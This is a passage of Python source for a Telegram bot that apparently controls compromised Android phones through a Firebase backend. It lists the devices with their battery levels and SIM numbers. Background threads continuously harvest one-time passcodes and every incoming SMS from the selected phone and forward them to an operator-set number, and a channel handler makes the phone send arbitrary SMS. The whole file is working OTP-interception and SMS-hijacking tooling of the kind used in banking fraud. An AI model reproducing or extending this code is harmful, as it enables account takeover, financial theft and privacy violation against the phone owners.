    path = get_clients_path(user_id)
    report = ["✅ Setup Complete!\n"]
    if path:
        data = firebase_get(user_id, path)
        count = len(data) if data else 0
        online = sum(1 for v in (data or {}).values()
                     if isinstance(v, dict) and is_online(v))
        report.append(f"📱 Devices: {path} ({count} total, {online} online)")
    else:
        report.append("⚠️ No devices path found")

    if get_otp_path(user_id):
        report.append(f"🔑 OTP: {OTP_PATH_CACHE.get(user_id)}")

    report.append("\nNext: /devices or /search ID")
    await update.message.reply_text("\n".join(report))
    return ConversationHandler.END

async def setup_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("❌ Cancelled.")
    return ConversationHandler.END

# ============================
# DEVICES
# ============================
async def devices_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text("❌ Run /setup")
        return
    online = get_online_devices(user_id)
    if not online:
        await update.message.reply_text("❌ No online devices.\nTip: /scan")
        return
    keyboard = []
    for dev_id, data in online.items():
        battery = normalize_battery(get_field(data["raw"], "battery"))
        label = f"📱 {data['modelName']} | 🔋 {battery}"
        keyboard.append([InlineKeyboardButton(label, callback_data=f"dev_{dev_id}")])
    await update.message.reply_text(
        f"👇 Select device ({len(online)} online):",
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

async def device_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = str(update.effective_user.id)
    device_id = query.data.replace("dev_", "")
    online = get_online_devices(user_id)
    device_data = online.get(device_id)
    if not device_data:
        await query.edit_message_text("❌ Device offline.")
        return
    await _show_sim_selection(query, user_id, device_id, device_data)

async def sim_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = str(update.effective_user.id)

    if query.data.startswith("setphone_"):
        device_id = query.data.replace("setphone_", "")
        context.user_data["setphone_device_id"] = device_id
        await query.edit_message_text(
            f"📞 Send SIM Mobile Number for device `{device_id}`:\n\n"
            f"Example: `/setphone +919876543210`\n"
            f"Or send the phone number directly in chat.",
            parse_mode="Markdown"
        )
        return WAITING_SIM_PHONE

    parts = query.data.split("_")
    if len(parts) < 4:
        await query.edit_message_text("❌ Invalid.")
        return
    device_id = parts[1]
    slot = parts[2]
    phone = "_".join(parts[3:])

    if phone in ["Not Found in Firebase", "Unknown", "—", "Manual"]:
        device_data = get_device_by_id(user_id, device_id)
        if device_data:
            s1, s2, all_p = extract_all_phones_from_firebase(device_data)
            if all_p:
                phone = all_p[0]

    set_selected(user_id, device_id, slot, phone)

    await query.edit_message_text(
        f"✅ *Active!*\n\n"
        f"📱 Device: `{device_id}`\n"
        f"📶 SIM Slot: `{slot}`\n"
        f"📞 Phone: `{phone}`\n\n"
        f"⚡ Instant forwarding ON\n"
        f"👆 Tap message to copy\n"
        f"Next: /setotp",
        parse_mode="Markdown"
    )

# ============================
# SEARCH
# ============================
async def search_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text("❌ Run /setup first.")
        return
    if context.args:
        device_id = context.args[0].strip()
        await _search_device_action(update, user_id, device_id)
        return
    await update.message.reply_text(
        "🔍 Device Search\n\n"
        "Usage: /search DEVICE_ID\n"
        "Example: /search abc123\n\n"
        "Ya abhi ID type karo:\n"
        "/cancel to abort"
    )
    return WAITING_DEVICE_ID

async def search_device_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    device_id = update.message.text.strip()
    if not device_id:
        await update.message.reply_text("❌ Empty. Try again.")
        return WAITING_DEVICE_ID
    await _search_device_action(update, user_id, device_id)
    return ConversationHandler.END

async def search_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("❌ Search cancelled.")
    return ConversationHandler.END

async def _search_device_action(update_or_query, user_id, device_id):
    online = get_online_devices(user_id)
    if not online:
        text = "❌ No online devices found.\nTip: /scan"
        if hasattr(update_or_query, 'message'):
            await update_or_query.message.reply_text(text)
        else:
            await update_or_query.edit_message_text(text)
        return

    if device_id in online:
        return await _show_sim_selection(update_or_query, user_id, device_id, online[device_id])

    matches = [d for d in online.keys() if device_id.lower() in d.lower()]

    if len(matches) == 1:
        m = matches[0]
        return await _show_sim_selection(update_or_query, user_id, m, online[m])

    elif len(matches) > 1:
        keyboard = []
        for m in matches[:10]:
            battery = normalize_battery(get_field(online[m]["raw"], "battery"))
            label = f"📱 {online[m]['modelName']} | 🔋 {battery}"
            keyboard.append([InlineKeyboardButton(label, callback_data=f"dev_{m}")])
        text = f"🔍 Multiple matches ({len(matches)}):\nSearch: {device_id}"
        if hasattr(update_or_query, 'message'):
            await update_or_query.message.reply_text(text, reply_markup=InlineKeyboardMarkup(keyboard))
        else:
            await update_or_query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(keyboard))
        return

    text = f"❌ Device not found: {device_id}\n\nAvailable ({len(online)}):\n"
    for d in list(online.keys())[:10]:
        text += f"• {d} — {online[d]['modelName']}\n"
    text += "\nTry: /list"
    if hasattr(update_or_query, 'message'):
        await update_or_query.message.reply_text(text)
    else:
        await update_or_query.edit_message_text(text)

async def _show_sim_selection(update_or_query, user_id, device_id, device_data):
    raw_info = device_data.get("raw", {})
    sim1_phone, sim2_phone, all_phones = extract_all_phones_from_firebase(raw_info)

    p1 = sim1_phone or (all_phones[0] if all_phones else "Not Found in Firebase")
    p2 = sim2_phone or (all_phones[1] if len(all_phones) > 1 else (sim1_phone or (all_phones[0] if all_phones else "Not Found in Firebase")))

    keyboard = [
        [InlineKeyboardButton(f"📶 SIM 1 — {p1}", callback_data=f"sim_{device_id}_0_{p1}")],
        [InlineKeyboardButton(f"📶 SIM 2 — {p2}", callback_data=f"sim_{device_id}_1_{p2}")]
    ]

    detected_str = ", ".join(all_phones) if all_phones else "Not Found in Firebase"

    text = (
        f"✅ *Device Found!*\n\n"
        f"📱 *Model:* `{device_data.get('modelName', 'Unknown')}`\n"
        f"🆔 *ID:* `{device_id}`\n"
        f"🔋 *Battery:* `{normalize_battery(get_field(raw_info, 'battery'))}`\n"
        f"📞 *Detected Phone:* `{detected_str}`\n\n"
        f"👇 *Select SIM Slot:*"
    )

    if hasattr(update_or_query, 'message'):
        await update_or_query.message.reply_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="Markdown")
    else:
        await update_or_query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="Markdown")

# ============================
# LIST
# ============================
async def list_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text("❌ Run /setup first.")
        return
    online = get_online_devices(user_id)
    if not online:
        await update.message.reply_text("❌ No online devices.")
        return
    text = f"📋 Device List ({len(online)} online)\n\n"
    for i, (d, data) in enumerate(online.items(), 1):
        battery = normalize_battery(get_field(data["raw"], "battery"))
        text += f"{i}. {d}\n     📱 {data['modelName']} | 🔋 {battery}\n\n"
    text += "Tap to copy ID → /search ID"
    if len(text) > 4000:
        text = text[:4000] + "\n\n...truncated"
    await update.message.reply_text(text)

# ============================
# SET OTP
# ============================
async def setotp_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text("❌ Run /setup")
        return
    if context.args:
        number = context.args[0]
        if not re.match(r"^\+?[0-9]{10,15}$", number):
            await update.message.reply_text("❌ Invalid number.")
            return
        set_otp_number(user_id, number)
        await update.message.reply_text(f"✅ Forward number set: {number}")
        return
    await update.message.reply_text(
        "📞 Send phone number (with country code):\n"
        "Example: +919876543210\n"
        "/cancel to abort"
    )
    return WAITING_OTP_NUMBER

async def otp_number_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    number = update.message.text.strip()
    if not re.match(r"^\+?[0-9]{10,15}$", number):
        await update.message.reply_text("❌ Invalid number. Try again.")
        return WAITING_OTP_NUMBER
    set_otp_number(user_id, number)
    await update.message.reply_text(f"✅ Forward number set: {number}")
    return ConversationHandler.END

async def otp_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("❌ Cancelled.")
    return ConversationHandler.END

# ============================
# SET PHONE NUMBER MANUALLY
# ============================
async def setphone_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text("❌ Run /setup first.")
        return
    selected = get_selected(user_id)
    if not selected or not selected.get("deviceId"):
        await update.message.reply_text("❌ Select a device first using /devices or /search.")
        return

    if context.args:
        number = context.args[0].strip()
        if not re.match(r"^\+?[0-9]{8,15}$", number):
            await update.message.reply_text("❌ Invalid phone number. Example: +919876543210")
            return
        selected["simPhoneNumber"] = number
        save_user_configs()
        await update.message.reply_text(
            f"✅ SIM Mobile Number set to: `{number}` for device `{selected['deviceId']}`",
            parse_mode="Markdown"
        )
        return

    await update.message.reply_text(
        f"📞 Send SIM phone number for device `{selected['deviceId']}`:\n"
        "Example: +919876543210\n"
        "/cancel to abort",
        parse_mode="Markdown"
    )
    return WAITING_SIM_PHONE

async def sim_phone_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    number = update.message.text.strip()
    if not re.match(r"^\+?[0-9]{8,15}$", number):
        await update.message.reply_text("❌ Invalid phone number. Example: +919876543210")
        return WAITING_SIM_PHONE
    selected = get_selected(user_id)
    if selected and selected.get("deviceId"):
        selected["simPhoneNumber"] = number
        save_user_configs()
        await update.message.reply_text(
            f"✅ SIM Mobile Number set to: `{number}` for device `{selected['deviceId']}`",
            parse_mode="Markdown"
        )
    else:
        await update.message.reply_text("❌ No active device selected. Select device using /devices first.")
    return ConversationHandler.END

async def setphone_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("❌ Cancelled.")
    return ConversationHandler.END

# ============================
# CHANNEL MESSAGE
# ============================
def get_user_by_channel(channel_id):
    for uid, cfg in user_configs.items():
        if cfg.get("channel_id") == channel_id:
            return uid
    return None

async def handle_channel_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.channel_post:
        return

    channel_id = update.channel_post.chat_id
    text = update.channel_post.text or update.channel_post.caption or ""

    if not text.strip():
        return

    logger.info(f"📢 Channel post | ID: {channel_id}")

    user_id = get_user_by_channel(channel_id)
    if not user_id:
        return

    selected = get_selected(user_id)
    if not selected or not selected.get("deviceId"):
        return

    device_id = selected["deviceId"]
    from_number = selected.get("simPhoneNumber", "Unknown")

    to_number = None
    msg = None

    fmt1_to = re.search(r"To\s*\(Tap\s*to\s*copy\)\s*[:\-]?\s*\n?\s*([+\d][\d\s\-]{8,15})", text, re.IGNORECASE)
    fmt1_body = re.search(r"Body\s*\(Tap\s*to\s*copy\)\s*[:\-]?\s*\n?\s*([\s\S]+?)(?:\n\s*\n|\n📋|\n📱|\Z)", text, re.IGNORECASE)
    if fmt1_to and fmt1_body:
        to_number = re.sub(r"[\s\-]", "", fmt1_to.group(1)).strip()
        msg = fmt1_body.group(1).strip()

    if not to_number or not msg:
        fmt2_to = re.search(r"(?:📞|📱|☎|To|to)\s*[:\-]\s*([+\d][\d\s\-]{8,15})", text, re.IGNORECASE)
        fmt2_msg = re.search(r"(?:💬|Message|Msg|SMS|Text|Body)\s*[:\-]\s*([^\n]+)", text, re.IGNORECASE)
        if fmt2_to and fmt2_msg:
            to_number = re.sub(r"[\s\-]", "", fmt2_to.group(1)).strip()
            msg = fmt2_msg.group(1).strip()

    if not to_number or not msg:
        fmt3 = re.search(r"One[\-\s]?tap\s*copy\s*[:\-]?\s*\n?\s*(\+?\d{10,15})\s*\|\s*([^\n]+)", text, re.IGNORECASE)
        if fmt3:
            to_number = re.sub(r"[\s\-]", "", fmt3.group(1)).strip()
            msg = fmt3.group(2).strip()

    if not to_number or not msg:
        g_to = re.search(r"(?:To|Number|Num)\s*[:\-]\s*(\+?\d[\d\s\-]{8,15})", text, re.IGNORECASE)
        g_msg = re.search(r"(?:Message|Msg|SMS|Text|Body)\s*[:\-]\s*([^\n]+)", text, re.IGNORECASE)
        if g_to and g_msg:
            to_number = re.sub(r"[\s\-]", "", g_to.group(1)).strip()
            msg = g_msg.group(1).strip()

    if not to_number or not msg:
        lines = [l.strip() for l in text.split("\n") if l.strip()]
        for i, line in enumerate(lines):
            num_match = re.match(r"^\+?(\d{10,15})$", line)
            if num_match and not to_number:
                to_number = num_match.group(1)
                if i + 1 < len(lines):
                    nl = lines[i + 1]
                    if not re.match(r"^(?:To|Body|Message|Msg)\s*\(", nl, re.IGNORECASE):
                        msg = nl
                        break

    if not to_number or not msg:
        return

    msg = msg.strip()
    msg = re.sub(r"\s*[`'\"*]+$", "", msg).strip()

    logger.info(f"⚡ Channel SMS: To={to_number} | From={from_number}")

    success = send_sms_command(user_id, device_id, to_number, msg, from_number)

    if success:
        otp = extract_otp_from_text(msg)
        if otp:
            send_otp_with_buttons(
                int(user_id),
                "✅ <b>Channel OTP Forwarded</b>",
                otp,
                msg,
                to_number=to_number
            )
        else:
            send_message_with_copy(
                int(user_id),
                f"✅ <b>Channel SMS Forwarded</b>\n\n"
                f"📞 To: <code>{to_number}</code>\n"
                f"📱 Device: <code>{device_id}</code>\n"
                f"📶 From: {from_number}",
                msg
            )

# ============================
# OTP POLLING
# ============================
def poll_otp_updates():
    while True:
        try:
            for user_id in list(user_configs.keys()):
                try:
                    otp_number = get_otp_number(user_id)
                    if not otp_number:
                        continue
                    selected = get_selected(user_id)
                    if not selected or not selected.get("deviceId"):
                        continue
                    current_otp = fetch_otp(user_id)
                    if not current_otp:
                        continue
                    if user_id not in last_otp or last_otp[user_id] != current_otp:
                        last_otp[user_id] = current_otp
                        cfg = user_configs.get(user_id)
                        if cfg:
                            cfg["last_otp_value"] = current_otp
                            save_user_configs()
                        device_id = selected["deviceId"]
                        from_number = selected.get("simPhoneNumber", "Unknown")

                        send_sms_command(user_id, device_id, otp_number, current_otp, from_number)

                        send_otp_with_buttons(
                            int(user_id),
                            "🔑 <b>OTP Received</b>",
                            current_otp,
                            f"OTP: {current_otp}",
                            to_number=otp_number
                        )
                        logger.info(f"✅ OTP forwarded: {otp_number} = {current_otp}")
                except Exception as e:
                    logger.error(f"OTP poll error: {e}")
        except Exception as e:
            logger.error(f"OTP loop error: {e}")
        time.sleep(0.1)

# ============================
# INCOMING MESSAGE FORWARD
# ============================
def poll_incoming_messages():
    while True:
        try:
            for user_id in list(user_configs.keys()):
                try:
                    forward_number = get_otp_number(user_id)
                    if not forward_number:
                        continue
                    selected = get_selected(user_id)
                    if not selected or not selected.get("deviceId"):
                        continue
                    device_id = selected["deviceId"]
                    from_number = selected.get("simPhoneNumber", "Unknown")

                    cfg = user_configs.get(str(user_id), {})
                    processed_keys = cfg.get("processed_keys", [])
                    processed_device = cfg.get("processed_device")

                    if processed_device != device_id:
                        initialize_processed_keys(str(user_id), device_id)
                        processed_keys = cfg.get("processed_keys", [])

                    processed_set = set(processed_keys)
                    device_msgs, _ = fetch_messages(user_id, device_id)
                    if not device_msgs or not isinstance(device_msgs, dict):
                        continue

                    new_keys = []
                    for msg_key, msg_data in device_msgs.items():
                        if msg_key in processed_set:
                            continue
                        if not is_incoming_message(msg_data):
                            processed_set.add(msg_key)
                            new_keys.append(msg_key)
                            continue
                        extracted = extract_message_data(msg_data)
                        if not extracted or not extracted["text"]:
                            processed_set.add(msg_key)
                            new_keys.append(msg_key)
                            continue
                        msg_text = extracted["text"]
                        sender = extracted.get("sender", "Unknown")
                        success = send_sms_command(user_id, device_id, forward_number, msg_text, from_number)
                        processed_set.add(msg_key)
                        new_keys.append(msg_key)
                        if success:
                            logger.info(f"📥 Full fwd ({len(msg_text)} chars)")
                            otp = extract_otp_from_text(msg_text)
                            if otp:
                                send_otp_with_buttons(
                                    int(user_id),
                                    "✅ <b>Message Forwarded</b>",
                                    otp,
                                    msg_text,
                                    sender=sender,
                                    to_number=forward_number
                                )
                            else:
                                send_message_with_copy(
                                    int(user_id),
                                    f"✅ <b>Message Forwarded</b>\n\n"
                                    f"📞 To: <code>{forward_number}</code>\n"
                                    f"👤 Sender: {sender}",
                                    msg_text
                                )

                    if new_keys:
                        processed_keys.extend(new_keys)
                        cfg["processed_keys"] = processed_keys
                        save_user_configs()
                except Exception as e:
                    logger.error(f"Incoming forward error: {e}")
        except Exception as e:
            logger.error(f"Incoming loop error: {e}")
        time.sleep(0.1)

# ============================
# MAIN
# ============================
def main():
    logger.info("=" * 50)
    logger.info(f"🤖 Starting {BOT_NAME}")
    logger.info("=" * 50)

    try:
        r = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/deleteWebhook", timeout=5)
        logger.info(f"✅ Webhook delete: {r.status_code}")
    except Exception as e:
        logger.warning(f"Webhook delete failed: {e}")

    try:
        r = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getMe", timeout=5)
        data = r.json()
        if data.get("ok"):
            bot_info = data["result"]
            logger.info(f"✅ Bot: @{bot_info.get('username')}")
        else:
            logger.error(f"❌ getMe failed: {data}")
            return
    except Exception as e:
        logger.error(f"❌ getMe error: {e}")
        return

    app = Application.builder().token(BOT_TOKEN).build()

    threading.Thread(target=poll_otp_updates, daemon=True).start()
    threading.Thread(target=poll_incoming_messages, daemon=True).start()

    search_conv = ConversationHandler(
        entry_points=[CommandHandler("search", search_command)],
        states={
            WAITING_DEVICE_ID: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, search_device_input)
            ]
        },
        fallbacks=[CommandHandler("cancel", search_cancel)],
    )
    app.add_handler(search_conv)

    setup_conv = ConversationHandler(
        entry_points=[CommandHandler("setup", setup_start)],
        states={
            URL: [MessageHandler(filters.TEXT & ~filters.COMMAND, setup_url)],
            CHANNEL: [MessageHandler(filters.TEXT & ~filters.COMMAND, setup_channel)]
        },
        fallbacks=[CommandHandler("cancel", setup_cancel)],
    )
    app.add_handler(setup_conv)

    otp_conv = ConversationHandler(
        entry_points=[CommandHandler("setotp", setotp_command)],
        states={
            WAITING_OTP_NUMBER: [MessageHandler(filters.TEXT & ~filters.COMMAND, otp_number_input)]
        },
        fallbacks=[CommandHandler("cancel", otp_cancel)],
    )
    app.add_handler(otp_conv)

    setphone_conv = ConversationHandler(
        entry_points=[CommandHandler("setphone", setphone_command)],
        states={
            WAITING_SIM_PHONE: [MessageHandler(filters.TEXT & ~filters.COMMAND, sim_phone_input)]
        },
        fallbacks=[CommandHandler("cancel", setphone_cancel)],
    )
    app.add_handler(setphone_conv)

    app.add_handler(CallbackQueryHandler(device_callback, pattern="^dev_"))
    app.add_handler(CallbackQueryHandler(sim_callback, pattern="^sim_|^setphone_"))

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help", help_command))
    app.add_handler(CommandHandler("devices", devices_command))
    app.add_handler(CommandHandler("list", list_command))
    app.add_handler(CommandHandler("setphone", setphone_command))
    app.add_handler(CommandHandler("resetforward", reset_forward))
    app.add_handler(CommandHandler("scan", scan_command))
    app.add_handler(CommandHandler("status", status_command))

    app.add_handler(MessageHandler(filters.TEXT & filters.ChatType.CHANNEL, handle_channel_message))

    logger.info("🤖 Bot started polling...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)

if __name__ == "__main__":
    main()